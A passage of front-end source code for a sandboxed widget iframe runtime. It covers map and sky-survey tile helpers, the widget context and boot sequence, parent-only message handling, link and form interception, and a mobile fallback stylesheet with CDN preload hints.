// resolves it (see DARK_STYLE_VARIANT server-side).
function ctxMapTileUrl(style, opts){
  var scale = opts && Number(opts.scale) === 2 ? '&scale=2' : '';
  // Only meaningful for the dated NASA GIBS layers; ignored server-side otherwise.
  var date = opts && opts.date ? '&date=' + encodeURIComponent(opts.date) : '';
  return appOrigin + '/api/maps/tile?z={z}&x={x}&y={y}&style=' + encodeURIComponent(style || 'streets-v2') + (currentTheme.dark ? '&dark=1' : '') + scale + date;
}
// Street View is an IMAGE URL, not an RPC — same shape as ctxImage, so it drops
// straight into an <img src> in a popup with no await. heading is only sent when the
// widget actually chose one: omitting it lets the provider aim the camera at the
// requested coordinate, whereas sending 0 means due north (usually a wall).
function ctxStreetViewUrl(p){
  p = p || {};
  var q = 'lat=' + encodeURIComponent(Number(p.lat)) + '&lng=' + encodeURIComponent(Number(p.lng));
  if (p.heading !== undefined && p.heading !== null) q += '&heading=' + encodeURIComponent(Number(p.heading));
  if (p.pitch !== undefined && p.pitch !== null) q += '&pitch=' + encodeURIComponent(Number(p.pitch));
  if (p.fov !== undefined && p.fov !== null) q += '&fov=' + encodeURIComponent(Number(p.fov));
  if (p.width) q += '&w=' + encodeURIComponent(Number(p.width));
  if (p.height) q += '&h=' + encodeURIComponent(Number(p.height));
  return appOrigin + '/api/maps/streetview?' + q;
}
// Per-style attribution and zoom ceiling. Mirrors CELESTIAL_MAP_STYLES server-side;
// keep the two in sync by hand (this file is the srcdoc string, it cannot import).
// Attribution is a LICENSING requirement, not decoration — a Moon map crediting
// Google is simply wrong, so it has to vary by style rather than being one constant.
var MAP_BODIES = {
  moon: { attribution: 'NASA/GSFC/ASU — LRO WAC global mosaic', maxZoom: 8 },
  mars: { attribution: 'NASA/JPL/USGS — Viking MDIM 2.1 colour mosaic', maxZoom: 7 },
  // NASA GIBS Earth-observation layers. 512px tiles and EPSG:4326, same as the bodies.
  earth: { attribution: 'MODIS Terra corrected reflectance — NASA EOSDIS GIBS/Worldview', maxZoom: 8, dated: true },
  'earth-night': { attribution: 'VIIRS Black Marble — NASA EOSDIS GIBS/Worldview', maxZoom: 7 },
  'earth-sst': { attribution: 'GHRSST L4 MUR SST — NASA EOSDIS GIBS/Worldview', maxZoom: 6, dated: true },
  bluemarble: { attribution: 'Blue Marble shaded relief — NASA EOSDIS GIBS/Worldview', maxZoom: 7 }
};
// Mirrors SKY_SURVEYS server-side (see skyTileAccess.ts) — keep in sync by hand.
var SKY_ATTRIB = {
  dss: 'DSS colour — CDS/aladin.u-strasbg.fr',
  dss2: 'DSS2 — CDS/aladin.u-strasbg.fr',
  '2mass': '2MASS — IPAC/Caltech & CDS',
  wise: 'AllWISE — NASA/JPL-Caltech & CDS',
  milkyway: 'Mellinger optical survey — CDS'
};
// Aerial imagery may come from either provider — Google where its Map Tiles API will
// serve satellite, a keyless fallback where it refuses (EEA-billed projects get a hard
// 403). Which one drew a given tile is decided per-deployment, server-side, at request
// time, so this string credits BOTH: over-crediting is harmless, while crediting only
// Google for a tile the fallback drew is the licence breach. Mirrors
// attributionForStyle() in server/utils/mapTileAccess.ts — keep the two in sync.
var MAP_IMAGERY_STYLES = { satellite: 1, hybrid: 1 };
var ESRI_ATTRIB = 'Imagery © Esri, Maxar, Earthstar Geographics';
// Where the fallback imagery stops being real. Past this it answers a grey
// "Map data not yet available" tile rather than a 404, which reads as a broken widget
// — so this goes to Leaflet as maxNativeZoom and it upscales instead.
var IMAGERY_MAX_NATIVE_ZOOM = 20;
var map = {
  tileUrl: ctxMapTileUrl,
  attribution: '© Google',
  attributionFor: function(style){
    if (style === 'labels') return ESRI_ATTRIB;
    if (MAP_IMAGERY_STYLES[style]) return '© Google · ' + ESRI_ATTRIB;
    return (MAP_BODIES[style] && MAP_BODIES[style].attribution) || '© Google';
  },
  // Matches MAX_TILE_ZOOM server-side. Exposed so a widget can pass it as Leaflet's
  // maxZoom instead of silently inheriting Leaflet's default 18 — which is two
  // levels short of reading a street name.
  maxZoom: 22,
  maxZoomFor: function(style){ return (MAP_BODIES[style] && MAP_BODIES[style].maxZoom) || 22; },
  maxNativeZoomFor: function(style){
    if (MAP_IMAGERY_STYLES[style]) return IMAGERY_MAX_NATIVE_ZOOM;
    return (MAP_BODIES[style] && MAP_BODIES[style].maxZoom) || 22;
  },
  // The label overlay for imagery — a transparent no-op wherever the base imagery
  // already carries labels, so a widget stacks it unconditionally.
  labelsUrl: function(){ return ctxMapTileUrl('labels'); },
  // The non-Earth bodies, so a widget can offer them without hard-coding the list.
  bodies: ['moon', 'mars'],
  // NASA Earth-observation layers. 'earth' and 'earth-sst' accept an ISO { date } in
  // tileUrl's options, back to 2000 — the same tile on a different day is different
  // imagery, which is the whole point of them.
  earthLayers: ['earth', 'earth-night', 'earth-sst', 'bluemarble'],
  // Every style whose tiles are EPSG:4326 512px rather than Web Mercator 256px. A
  // widget MUST give Leaflet crs: L.CRS.EPSG4326 and tileSize: 512 for these.
  isGeographic: function(style){ return !!MAP_BODIES[style]; },
  // Deep-sky surveys. skyUrl() returns a HiPS survey BASE url — hand it straight to a
  // HiPS client (Aladin Lite), which appends Norder/Dir/Npix itself. This is NOT an
  // {z}/{x}/{y} template and will not work in L.tileLayer: the sky is tiled with
  // HEALPix, not a rectangular grid.
  skySurveys: ['dss', 'dss2', '2mass', 'wise', 'milkyway'],
  skyUrl: function(survey){ return appOrigin + '/api/maps/sky/' + encodeURIComponent(survey || 'dss'); },
  skyAttributionFor: function(survey){ return SKY_ATTRIB[survey] || 'CDS/aladin.u-strasbg.fr'; },
  streetViewUrl: ctxStreetViewUrl,
  streetViewAt: (p) => request('mapStreetViewAt', p || {}),
  geocode: (q) => request('mapGeocode', { q: q }),
  reverseGeocode: (lat, lng) => request('mapGeocode', { lat: lat, lng: lng })
};
// NOTE: cleanModuleCode / hasWidgetExport / hasLinkExport used to live here — ~25 lines
// of doubly-escaped regex inside a template literal, which made them the least testable
// code in the repo and a near-duplicate of app/codegen/sanitize.ts. Stripping prose and
// markdown fences off model output is a HOST concern and now happens there, per file,
// before linking. This document receives module URLs, never raw text.
// The ONE ctx literal. Extracted so mode:'repl' (below) hands the Terminal the
// exact object a widget gets — if the two were built separately they would drift,
// and contractDrift.test.ts only checks that this document MENTIONS each method,
// so a repl-only omission would pass unnoticed.
function buildWidgetCtx(user){
  const root = document.getElementById('root');
  const onThemeChange = (cb) => { if (typeof cb === 'function') themeCbs.push(cb); return () => { const i = themeCbs.indexOf(cb); if (i >= 0) themeCbs.splice(i, 1); }; };
  const onResume = (cb) => { if (typeof cb === 'function') resumeCbs.push(cb); return () => { const i = resumeCbs.indexOf(cb); if (i >= 0) resumeCbs.splice(i, 1); }; };
  const onPause = (cb) => { if (typeof cb === 'function') pauseCbs.push(cb); return () => { const i = pauseCbs.indexOf(cb); if (i >= 0) pauseCbs.splice(i, 1); }; };
  return { mount: root, data, embed, store, theme: currentTheme, onThemeChange, onResume, onPause, get paused(){ return screenPaused; }, state: widgetState, setState, emit: busEmit, on: busOn, onCleanup: (fn) => cleanups.push(fn), image: ctxImage, video: ctxVideo, audio: ctxAudio, map, files, user: (user && typeof user === 'object') ? user : null, usage, scores, api, room, wallet, backend, app, realtime, db, glance };
}
// ONE import map per document. The host guarantees this by keying the iframe on the
// whole file tree (see frameKey), so any change to any file produces a NEW document
// rather than a second map in this one. If this ever throws, the host reused a frame it
// should have rebuilt — which would silently run stale code, so it is worth the noise.
// Set the moment an 'init' arrives — see the ordering invariant in capture().
var booted = false;
var importMapInstalled = false;
function installImportMap(imports){
  if (importMapInstalled) throw new Error('Widget files changed without a fresh sandbox — rerender the widget.');
  importMapInstalled = true;
  var s = document.createElement('script');
  s.type = 'importmap';
  s.textContent = JSON.stringify({ imports: imports });
  document.head.appendChild(s);
}
// boot() drops the callback lists so the new module starts clean. A data:pause
// that already landed (the host replays it on ready, before the deferred init)
// leaves screenPaused set and rAF parked. The fresh onPause callbacks register
// during render and would otherwise miss that transition: ctx.paused stays true
// while the widget never hears it and keeps running.
function replayPause(){
  if (!screenPaused || pauseNotified) return;
  pauseNotified = true;
  setRafPaused(true);
  pauseCbs.forEach(cb => { try{ cb(); }catch(e){ console.error(e); } });
}
async function boot(m){
  const mode = m.mode, theme = m.theme, state = m.state, user = m.user;
  cleanups.forEach(fn => { try{ fn(); }catch(e){} }); cleanups = [];
  busHandlers.clear(); linkHandlers.A.clear(); linkHandlers.B.clear();
  currentTrace = ''; linkReady = false; linkQueue = [];
  // parkedBus is deliberately NOT cleared: what is in it arrived for THIS document
  // between 'ready' and this init, and is what the module about to render needs.
  parkUntil = Infinity;
  // Room handler registries reset with the module; the host resets its own
  // "widget wants room deliveries" flag on each 'ready', so the next handler
  // registration re-sends room:subscribe.
  roomEventHandlers.clear(); roomChangeHandlers = []; roomMemberHandlers = []; roomSubscribed = false;
  // Same for the app channels: the host drops every acquired channel on 'ready',
  // so the fresh module's first subscribe() re-sends realtime:subscribe (and the
  // first presence() re-sends realtime:presence).
  realtimeHandlers.clear(); presenceHandlers.clear(); presenceLast.clear();
  themeCbs = []; resumeCbs = []; pauseCbs = []; pauseNotified = false; setTheme(theme);
  widgetState = (state && typeof state === 'object') ? state : {};
  const root = document.getElementById('root'); root.innerHTML='';
  // Terminal mode (the Logs tab). Build the SAME ctx a widget gets, publish it
  // for the REPL, and stop: no cleanModuleCode, no data: URL, no import(), no
  // render(). This frame exists so ctx.data.history(...) can be typed by hand,
  // and it must never become a second live instance of the widget — that would
  // double every subscription, re-run every side effect, and race the real
  // frame's ctx.store/ctx.setState writes.
  //
  // ctx.mount stays the real (empty) #root rather than null, so a pasted widget
  // snippet doing ctx.mount.appendChild / getBoundingClientRect() still works.
  if (mode === 'repl') { armRepl(buildWidgetCtx(user)); replayPause(); return; }
  try {
    // Linking happened on the HOST (see ~/widgets/moduleGraph): this frame receives a
    // data: URL for the entry module and, for a multi-file widget, an import map keyed
    // by bare '@w/<path>' specifiers. A single-file widget carries no map at all, so its
    // path through here is what it always was.
    //
    // The map MUST be installed before the first import() — that ordering is the whole
    // reason this script is classic rather than a module.
    if (m.linkError) throw new Error(m.linkError);
    if (m.imports) installImportMap(m.imports);
    const mod = await import(m.entryUrl);
    if (mode === 'link') {
      if (typeof mod.connect !== 'function') throw new Error('Link module has no connect() export');
      const ctx = {
        fromA: (t, cb) => linkOn('A', t, cb), fromB: (t, cb) => linkOn('B', t, cb),
        toA: (t, p) => linkSend('A', t, p), toB: (t, p) => linkSend('B', t, p),
        onCleanup: (fn) => cleanups.push(fn)
      };
      await mod.connect(ctx);
      // Handlers are registered — release anything that arrived while importing.
      flushLinkQueue();
    } else {
      if (typeof mod.render !== 'function') throw new Error('Widget module has no render() export');
      await mod.render(buildWidgetCtx(user));
    }
  } catch(err){ showError(err); }
  // A widget/link frame is NOT a terminal. Settling replArmed with null makes an
  // eval:request sent here answer with an error instead of hanging until the
  // host's timeout.
  //
  // 'boot:done' tells the host this document has something to show (or an error
  // panel) so it can take its loading indicator down. Sent from the finally so a
  // throwing render() ends the wait too — a stuck spinner over a red error panel
  // reads as "still working" when nothing is.
  // A wire whose module threw never reached flushLinkQueue(), so release it here too:
  // the queue exists to bridge the import, not to hold events for a frame that is
  // never going to handle them.
  // The parked wire values get a short grace past boot for a render() that subscribes
  // after one more await; see parkedBus.
  finally { replayPause(); if (mode === 'link') flushLinkQueue(); parkUntil = Date.now() + PARK_GRACE_MS; armRepl(null); parent.postMessage({ __nexow:true, type:'boot:done' }, '*'); }
}
window.addEventListener('message', (e) => {
  // Only the HOST may drive this document. Without this, any nested browsing
  // context the widget creates — an iframe it appends, a frame a CDN library
  // opens — could postMessage up and forge an 'init' (booting arbitrary code
  // into this frame), a 'data:response' (spoofing an account or market result
  // the widget then trusts and trades on), or an 'eval:request'. Comparing
  // WindowProxy identities is allowed cross-origin; it reads no properties.
  // It also rejects a MessageEvent synthesized inside this document (source null).
  if (e.source !== parent) return;
  const m = e.data; if(!m || m.__nexow !== true) return;
  if (m.type === 'init') { appOrigin = typeof m.appOrigin === 'string' ? m.appOrigin : ''; booted = true; boot(m); }
  else if (m.type === 'eval:request'){ runEval(m.reqId, m.source); }
  else if (m.type === 'capture:request'){ capture(m.reqId, m.opts); }
  else if (m.type === 'perf:request'){ perfReply(m.reqId); }
  else if (m.type === 'theme:update'){ setTheme(m.theme); themeCbs.forEach(cb => { try{ cb(currentTheme); }catch(e){ console.error(e); } }); }
  else if (m.type === 'data:pause'){ const was = screenPaused; screenPaused = true; setRafPaused(true); if (!was) { pauseNotified = true; pauseCbs.forEach(cb => { try{ cb(); }catch(e){ console.error(e); } }); } }
  else if (m.type === 'data:resume'){ screenPaused = false; pauseNotified = false; setRafPaused(false); resumeCbs.forEach(cb => { try{ cb(); }catch(e){ console.error(e); } }); }
  else if (m.type === 'files:changed'){ fanout(fileChangeCbs, m.files || []); }
  else if (m.type === 'files:dropped'){ fanout(fileDropCbs, m.files || []); }
  else if (m.type === 'files:response' || m.type === 'data:response' || m.type === 'embed:response' || m.type === 'store:response' || m.type === 'glance:response' || m.type === 'usage:response' || m.type === 'scores:response' || m.type === 'api:response' || m.type === 'room:response' || m.type === 'wallet:response'){ const p = pending.get(m.reqId); if(!p) return; pending.delete(m.reqId); m.error ? p.reject(new Error(m.error)) : p.resolve(m.result); }
  // The app replies carry an { ok, result | error } envelope: ONLY ok:false rejects,
  // so a null/false/[] result (an environmental state) resolves as a value.
  else if (m.type === 'backend:response' || m.type === 'app:response' || m.type === 'db:response' || m.type === 'realtime:response'){ const p = pending.get(m.reqId); if(!p) return; pending.delete(m.reqId); m.ok === false ? p.reject(new Error(typeof m.error === 'string' && m.error ? m.error : 'backend error')) : p.resolve(m.result === undefined ? null : m.result); }
  else if (m.type === 'realtime:event'){ realtimeDeliver(m); }
  else if (m.type === 'realtime:roster'){ presenceDeliver(m); }
  // A terminal subscription error is delivered TO THE WIDGET as cb(null, error), not just
  // logged. It used to dead-end in console.error, so a widget that only subscribes (no
  // history() call) had no way to learn its stream had died: it rendered blank forever with
  // no user-visible cause, and could not show the "Connect <provider>" message the codegen
  // prompt asks it to. The second argument is additive, so existing one-arg callbacks are
  // unaffected — they simply keep ignoring it.
  else if (m.type === 'data:tick'){ const cb = subs.get(m.subId); if(!cb) return; if (m.error){ subs.delete(m.subId); try { cb(null, { message: String(m.error) }); } catch(e){ console.error(e); } console.error('Live data subscription failed: ' + m.error); } else cb(m.candle); }
  else if (m.type === 'bus:deliver'){ busDeliver(m.topic, m.payload, m.trace); }
  else if (m.type === 'room:deliver'){ roomDeliver(m); }
  else if (m.type === 'link:in'){ linkIn(m.from, m.topic, m.payload, m.trace); }
});
window.addEventListener('pointerdown', () => {
  parent.postMessage({ __nexow:true, type:'focus' }, '*');
});
// Default chords from SHORTCUT_DEFS + digit screen jumps. Must stay in the
// iframe: preventDefault is too late once the event has been posted to the
// parent. Copy/paste/select-all (C/V/X/A) are left for the widget.
function nexowIsAppShortcut(e){
  const k = (e.key || '').toLowerCase();
  const c = e.code || '';
  if (e.metaKey || e.ctrlKey) {
    if (e.altKey && (k==='1'||k==='2'||k==='3'||k==='4'||k==='5'||k==='s')) return true;
    return k==='z'||k==='d'||k==='l'||k===','||k==='arrowleft'||k==='arrowright'||k==='n'||k==='s';
  }
  if (e.altKey) return k==='f'||k==='b'||k==='d';
  // Canvas zoom (+/−/0), with or without Shift. Match e.code: Shift on
  // Spanish plus is asterisk.
  if (!e.metaKey && !e.ctrlKey && !e.altKey && (
    k==='='||k==='+'||k==='-'||k==='_'||k==='0'||k==='*'
    || c==='Equal'||c==='Minus'||c==='Digit0'||c==='NumpadAdd'||c==='NumpadSubtract'||c==='Numpad0'
    || c==='BracketRight'||c==='Slash'
  )) return true;
  if (e.shiftKey) return k==='l'||k==='h'||k==='w'||k==='u'||k==='o'||k==='s'||k==='t';
  if (k>='1' && k<='9') return true;
  return k==='n'||k==='e'||k==='l'||k==='k'||k==='s'||k==='f'||k==='h'||k==='t'||k==='p'||k==='b'||k==='o'||k==='g'||k==='i'||k==='a'||k==='r'||k==='c'||k==='m'||k==='backspace'||k==='escape';
}
window.addEventListener('keydown', (e) => {
  const t = e.target;
  if (t instanceof HTMLInputElement || t instanceof HTMLTextAreaElement || (t && t.isContentEditable)) return;
  parent.postMessage({ __nexow:true, type:'keydown', key: e.key, code: e.code, altKey: e.altKey, shiftKey: e.shiftKey, metaKey: e.metaKey, ctrlKey: e.ctrlKey }, '*');
  // Swallow default app chords so they don't also type into the widget. Copy /
  // paste / select-all stay with the widget (Ctrl/Cmd + C/V/X/A).
  if (nexowIsAppShortcut(e)) e.preventDefault();
});
window.addEventListener('contextmenu', (e) => {
  e.preventDefault();
  parent.postMessage({ __nexow:true, type:'contextmenu', x: e.clientX, y: e.clientY }, '*');
});
// A link inside a widget cannot navigate anywhere useful: the sandbox is
// allow-scripts only, so target="_blank" is silently swallowed by the browser, a
// plain external href REPLACES this document (and the bridge goes silent), and a
// relative href resolves against the APP origin and hits X-Frame-Options: DENY.
// All three read to the user as "the link is broken". Report the click up instead
// and let the host decide what it means.
//
// BUBBLE phase, and we bail on defaultPrevented: a widget that owns its own
// <a href="#" onclick> tabs has already called preventDefault by the time we run,
// so it keeps working untouched — and that is also the documented opt-out, next to
// the explicit data-nexow-no-embed attribute. A capture-phase listener would break
// all of it. We never stopPropagation, so the widget's own delegated handlers
// still see every event.
//
// getAttribute('href'), NOT a.href: the IDL property has already been resolved by
// the browser against the srcdoc's inherited base (the app origin), which destroys
// exactly the distinction the host needs — "/alice" (an in-app profile route the
// codegen prompt asks for) versus a real external site.
function nexowSiteLinkAt(e){
  if (e.defaultPrevented || !e.isTrusted) return null;
  const sel = window.getSelection && window.getSelection();
  if (sel && !sel.isCollapsed) return null; // a text drag fires a click on mouseup
  const path = typeof e.composedPath === 'function' ? e.composedPath() : [];
  const node = path[0] || e.target;
  const a = node && node.closest ? node.closest('a[href], area[href]') : null;
  if (!a || a.hasAttribute('data-nexow-no-embed')) return null;
  const raw = (a.getAttribute('href') || '').trim();
  if (!raw || raw.charAt(0) === '#') return null;
  if (/^(javascript|data|blob|about|file|vbscript):/i.test(raw)) return null;
  return { a: a, raw: raw };
}
function nexowReportSiteOpen(e){
  if (e.button !== 0 && e.button !== 1) return;
  const hit = nexowSiteLinkAt(e);
  if (!hit) return;
  e.preventDefault();
  // The link's full rect, clamped to this iframe's viewport, so the host can morph
  // a card out of the actual link — and so a full-bleed or wrapped anchor can't
  // produce a flyer the size of the whole widget.
  const r = hit.a.getBoundingClientRect();
  const vw = document.documentElement.clientWidth || 0;
  const vh = document.documentElement.clientHeight || 0;
  const x = Math.max(0, r.left), y = Math.max(0, r.top);
  parent.postMessage({ __nexow:true, type:'site:open',
    href: hit.raw,
    text: (hit.a.textContent || '').trim().slice(0, 80),
    x: x, y: y,
    w: Math.max(8, Math.min(r.width, vw - x)),
    h: Math.max(8, Math.min(r.height, vh - y)),
    // Cmd/Ctrl/Shift or middle-click is the escape hatch — the host opens a real
    // browser tab instead of a widget. These modifiers do nothing at all today.
    // data-nexow-open="tab" asks for the same outcome explicitly: a widget cannot
    // window.open (no allow-popups), so this is the only way its own markup can
    // offer a working "open the real site" button.
    alt: e.button === 1 || !!(e.metaKey || e.ctrlKey || e.shiftKey)
      || hit.a.getAttribute('data-nexow-open') === 'tab' }, '*');
}
window.addEventListener('click', nexowReportSiteOpen);
window.addEventListener('auxclick', nexowReportSiteOpen);
// A <form> in here can only ever navigate: this frame is sandbox="allow-scripts"
// with no allow-forms, so the browser BLOCKS the submission and logs
// "Blocked form submission to '' because the form's frame is sandboxed". Generated
// widgets reach for a form constantly (any <input> inside one submits implicitly on
// Enter), and when they do, the user's typed entry vanishes with nothing on screen
// to explain it. Cancelling the default here makes Enter a no-op instead of a dead
// end — and it is capture-phase preventDefault, NOT stopPropagation, so the
// widget's own 'submit' handler still runs and can do the real work.
document.addEventListener('submit', (e) => { e.preventDefault(); }, true);
parent.postMessage({ __nexow:true, type:'ready' }, '*');
})();
<\/script></body></html>`

// Cached: the srcdoc string keys iframe identity in the runtimes, so it must be
// stable across calls within a session.
let _appSrcdoc: string | null = null
// The phone "rescue" stylesheet the mobile embed (/embed/w, /embed/ws, /embed/p → Runtime's
// fill-viewport) adds to every widget that has NOT declared itself mobile-ready (see
// MOBILE_READY_DIRECTIVE). It exists to keep sloppy generated widgets usable on a phone: no
// horizontal overflow, scrollable content, 16px inputs so iOS does not zoom.
//
// It used to be blunt (`#root *{max-width:100%!important}`, a canvas/svg height cap, forced
// button min-width/font-size, `overflow-wrap:anywhere`, dialog/fixed-overlay width caps) and
// that broke well-built widgets in the iOS app: grey Leaflet maps (absolute panes have no width,
// so their tiles collapsed), canvas circles drawn as ellipses, crushed edge-to-edge scrollers,
// inflated chips, labels wrapping mid-word, narrowed bottom sheets. So the rules are now:
// - wrapped in :where() wherever possible — ZERO specificity and no !important, so they act as
//   defaults and any rule the widget writes itself wins;
// - never applied inside a map library's container (MAP_EXCLUDE);
// - never touching canvas internals or arbitrary descendants (`*`).
const MAP_EXCLUDE = ':not(:where(.leaflet-container *,.maplibregl-map *,.mapboxgl-map *))'
const MOBILE_EMBED_CSS = [
  // Viewport lock: the document itself never scrolls or rubber-bands; #root is the scroller.
  'body{position:fixed;inset:0;width:100%;height:100%;overscroll-behavior:contain}',
  // #root fills the phone viewport exactly (forced, so a widget hard-coding its mount size still
  // fills the screen). Scrolling, touch and safe-area padding are defaults a widget may override
  // on ctx.mount (an inline style wins), so a widget that runs its own scroller is not doubled.
  '#root{height:100%!important;min-height:100%!important;width:100%!important;max-width:100vw!important;box-sizing:border-box!important}',
  ':where(#root){overflow:auto;-webkit-overflow-scrolling:touch;touch-action:manipulation;padding-bottom:max(0px,env(safe-area-inset-bottom))}',
  // A hard-coded desktop root layout (`width:900px`) is capped to the phone. Top level only:
  // capping every descendant crushed horizontal scroll strips and collapsed absolute panes.
  ':where(#root>*){max-width:100%;min-width:0}',
  // `width:100%` plus padding must not overflow by the padding (the most common sloppy-widget
  // overflow). Zero specificity, so a widget or library that wants content-box keeps it.
  `:where(#root *)${MAP_EXCLUDE}{box-sizing:border-box}`,
  // A single root element at least fills the viewport (backgrounds, centred empty states).
  // Its overflow is left alone: forcing it visible killed widgets' own scroll containers.
  ':where(#root>:only-child){min-height:100%}',
  // Intrinsically-sized media never overflow the width; height follows so aspect is kept.
  // Canvas and svg are deliberately absent — a widget sizes those itself (see the next rule).
  `:where(#root) :where(img,video,iframe)${MAP_EXCLUDE}{max-width:100%}`,
  `:where(#root) :where(img,video)${MAP_EXCLUDE}{height:auto}`,
  // The lone, UNSIZED canvas (#root > div > canvas, no inline height): give its wrapper a sane
  // phone height and fit the bitmap inside it without distortion. A canvas the widget sizes
  // (inline style height, or anything nested deeper) is not touched.
  '@supports selector(:has(*)){#root:has(>div>canvas:only-child:not([style*="height"]))>div:has(>canvas:only-child:not([style*="height"])){flex:0 0 min(48dvh,360px)!important;height:min(48dvh,360px)!important;min-height:180px!important;max-height:min(48dvh,360px)!important}#root>div>canvas:only-child:not([style*="height"]){max-width:100%;max-height:100%;object-fit:contain}}',
  // Wide tables scroll sideways inside their own box instead of widening the page.
  ':where(#root) :where(table){display:block;max-width:100%;overflow-x:auto;border-collapse:collapse}',
  // Form controls: readable font and a usable height by default...
  ':where(#root) :where(input,select,textarea,button){max-width:100%;font-family:inherit}',
  ':where(#root) :where(input:not([type=checkbox],[type=radio],[type=range],[type=color],[type=hidden]),select,textarea){min-height:40px}',
  ':where(#root) :where(textarea){resize:vertical}',
  // ...and 16px text in text fields is FORCED (id specificity): below 16px iOS zooms the whole
  // page on focus. Buttons are not included — they never trigger the zoom, and forcing their
  // size inflated chips and segmented controls.
  '#root input:not([type=checkbox],[type=radio],[type=range],[type=color],[type=hidden]),#root select,#root textarea{font-size:max(16px,1em)}',
  // Tap targets: a minimum HEIGHT on real buttons only (no min-width, no [role=button] — that
  // inflated heat-map cells and icon chips). A widget's own min-height still wins.
  ':where(#root) :where(button,input[type=button],input[type=submit],input[type=reset]){min-height:44px;touch-action:manipulation}',
  // Modals never exceed the viewport height (they scroll instead). No width cap: a full-width
  // bottom sheet must stay full width.
  ':where(#root) :where(dialog,[role="dialog"],[data-modal],.modal){max-height:calc(100dvh - 24px);overflow:auto}',
  // An unbreakable token (URL, hash) in running text wraps instead of widening the page.
  // break-word, not anywhere: it does not shrink min-content, so labels never split mid-word.
  ':where(#root) :where(p,h1,h2,h3,h4,h5,h6,li){overflow-wrap:break-word}'
].join('')

/** The opt-out: an entry module that carries this comment on its own line (within its first
 *  MOBILE_READY_SCAN_LINES lines) gets NO rescue stylesheet in the mobile embed — it is trusted
 *  to handle phone layout, scrolling and safe areas itself. */
export const MOBILE_READY_DIRECTIVE = '// nexow:mobile-ready'
const MOBILE_READY_SCAN_LINES = 20
const MOBILE_READY_LINE = /^\s*\/\/\s*nexow:mobile-ready\s*$/

/** True when the entry module's source opts out of the mobile rescue stylesheet. */
export function isMobileReady(entryCode: string | null | undefined): boolean {
  if (!entryCode) return false
  return entryCode.split('\n', MOBILE_READY_SCAN_LINES).some((line) => MOBILE_READY_LINE.test(line))
}

/**
 * The sandbox document with the app's own origin(s) allowed in img-src, media-src
 * and connect-src:
 * - the Supabase storage origin, so a dropped-image widget (imageWidgetCode) can
 *   display the file it just uploaded there. ASSETS ONLY — it is deliberately kept
 *   out of connect-src (see sandboxCsp).
 * - the app's own origin, so ctx.image(url)/ctx.video(url)/ctx.map.tileUrl() — which
 *   route through /api/connections/image, /api/connections/video and /api/maps/tile
 *   on THIS origin — both DISPLAY and can be read back by a library (a WebGL texture,
 *   a canvas composite, html-to-image's inliner). window is guarded because this
 *   module is also imported by unit tests with no DOM.
 * Falls back to the static SANDBOX_SRCDOC when neither is reachable.
 */
export function sandboxSrcdoc(opts?: {
  fillRootChild?: boolean
  /** The entry module's source: when it carries MOBILE_READY_DIRECTIVE, `fillRootChild` adds
   *  no rescue stylesheet (the base document already makes #root fill the frame). */
  entryCode?: string
  preloads?: readonly string[]
}): string {
  const base = baseSandboxSrcdoc()
  const doc = opts?.fillRootChild && !isMobileReady(opts.entryCode) ? withMobileFillRoot(base) : base
  return opts?.preloads?.length ? withModulePreloads(doc, opts.preloads) : doc
}

function baseSandboxSrcdoc(): string {
  if (_appSrcdoc) return _appSrcdoc
  let assets = ''
  let connect = ''
  try {
    // Lazy + guarded: this module is imported by unit tests with no Nuxt app.
    const url = (useRuntimeConfig().public as { supabase?: { url?: string } }).supabase?.url
    if (typeof url === 'string' && url) assets += ` ${new URL(url).origin}`
  } catch {
    // Outside a Nuxt app context — the static doc is the right answer there.
  }
  if (typeof window !== 'undefined' && window.location?.origin) {
    assets += ` ${window.location.origin}`
    connect += ` ${window.location.origin}`
  }
  _appSrcdoc = assets || connect
    ? SANDBOX_SRCDOC.replace(SANDBOX_CSP, sandboxCsp(assets, connect))
    : SANDBOX_SRCDOC
  return _appSrcdoc
}

const attr = (v: string) => v.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;').replace(/>/g, '&gt;')

/**
 * Start the widget's CDN libraries loading at DOCUMENT PARSE rather than when its code first
 * runs. A sandboxed (opaque-origin) frame never reads the HTTP cache — measured: a library
 * served `immutable` came off the network again on every reload — so every widget boot
 * downloads its libraries afresh, and it used to start only after the host handshake
 * (`init`) had delivered the code and the code had executed. With a busy main thread (a screen
 * of widgets booting) that gap is hundreds of milliseconds of idle network. The hints put the
 * fetch (and the connection setup behind it) in that gap.
 *
 * Defence in depth: only https URLs on the module CDNs the CSP already allows are emitted,
 * attribute-escaped — whatever the caller passes, this cannot inject markup or reach a new
 * origin. At most a handful, in order of appearance.
 */
export function withModulePreloads(srcdoc: string, urls: readonly string[]): string {
  const allowed = new Set<string>(MODULE_CDN_ORIGINS)
  const clean: URL[] = []
  for (const raw of urls) {
    let u: URL
    try {
      u = new URL(raw)
    } catch {
      continue
    }
    if (u.protocol === 'https:' && allowed.has(u.origin) && !clean.some((c) => c.href === u.href)) clean.push(u)
    if (clean.length >= 6) break
  }
  if (!clean.length) return srcdoc
  const origins = [...new Set(clean.map((u) => u.origin))].slice(0, 3)
  const hints =
    origins.map((o) => `<link rel="preconnect" href="${attr(o)}" crossorigin>`).join('')
    + clean.map((u) => `<link rel="modulepreload" href="${attr(u.href)}">`).join('')
  // Straight after the CSP meta (the first thing in <head>), so the policy governs the hints.
  // A replacer FUNCTION: a URL may legitimately contain `$`, which a replacement string would read as a pattern.
  return srcdoc.replace('<style>', () => `${hints}<style>`)
}

function withMobileFillRoot(srcdoc: string): string {
  if (srcdoc.includes(MOBILE_EMBED_CSS)) return srcdoc
  return srcdoc.replace('</style>', `${MOBILE_EMBED_CSS}</style>`)
}
